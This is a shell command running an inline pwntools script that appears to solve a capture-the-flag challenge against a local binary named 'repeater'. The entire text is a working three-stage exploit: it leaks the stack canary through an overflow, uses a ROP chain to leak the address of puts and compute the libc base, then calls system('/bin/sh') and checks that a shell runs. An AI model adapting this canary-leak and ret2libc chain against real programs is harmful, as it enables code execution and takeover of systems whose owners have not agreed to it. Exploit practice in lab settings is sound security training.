cd /home/kali/ctf/repeater
python3 <<'PYEOF'
from pwn import *
context(arch='amd64', os='linux', log_level='debug')   # must be amd64! pwntools defaults to i386

elf = ELF('./repeater')
libc = ELF('/usr/lib/x86_64-linux-gnu/libc.so.6')

POP_RDI = 0x400933
RET     = 0x4005f9
MAIN    = 0x4007d9
PUTS_PLT = elf.plt['puts']
PUTS_GOT = elf.got['puts']

io = process('./repeater')

# ---- stage 1: leak canary ----
io.recvuntil(b"Please enter it to me:")
io.send(b'A' * 40 + b'B')
leak = io.recvuntil(b"\n", drop=True)
canary = b'\x00' + leak[41:48]
assert len(canary) == 8, "canary leak length wrong: %r" % leak
log.success("canary = %#x" % u64(canary))

io.recvuntil(b"Do you want to continue?")
io.sendline(b"0")

# ---- stage 2: leak puts ----
io.recvuntil(b"Please enter it to me:")
payload = b'A' * 40 + canary + b'B' * 8 \
    + p64(POP_RDI) + p64(PUTS_GOT) + p64(PUTS_PLT) + p64(MAIN)
io.send(payload)
io.recvuntil(b"Do you want to continue?")
io.sendline(b"1")

io.recvuntil(b"hah,you are so stupid!!!\n")
puts_addr = u64(io.recvuntil(b"\n", drop=True).ljust(8, b'\x00'))
log.success("puts   = %#x" % puts_addr)

libc.address = puts_addr - libc.sym['puts']
log.success("libc   = %#x" % libc.address)

# ---- stage 3: system("/bin/sh") ----
io.recvuntil(b"Please enter it to me:")
binsh = next(libc.search(b"/bin/sh"))
payload = b'A' * 40 + canary + b'B' * 8 \
    + p64(RET) + p64(POP_RDI) + p64(binsh) + p64(libc.sym['system'])
io.send(payload)
io.recvuntil(b"Do you want to continue?")
io.sendline(b"1")

# got shell -> prove it works locally
io.sendline(b"echo PWNED_$(id -u)")
io.recvuntil(b"PWNED_")
log.success("SHELL OK")
io.interactive()
PYEOF
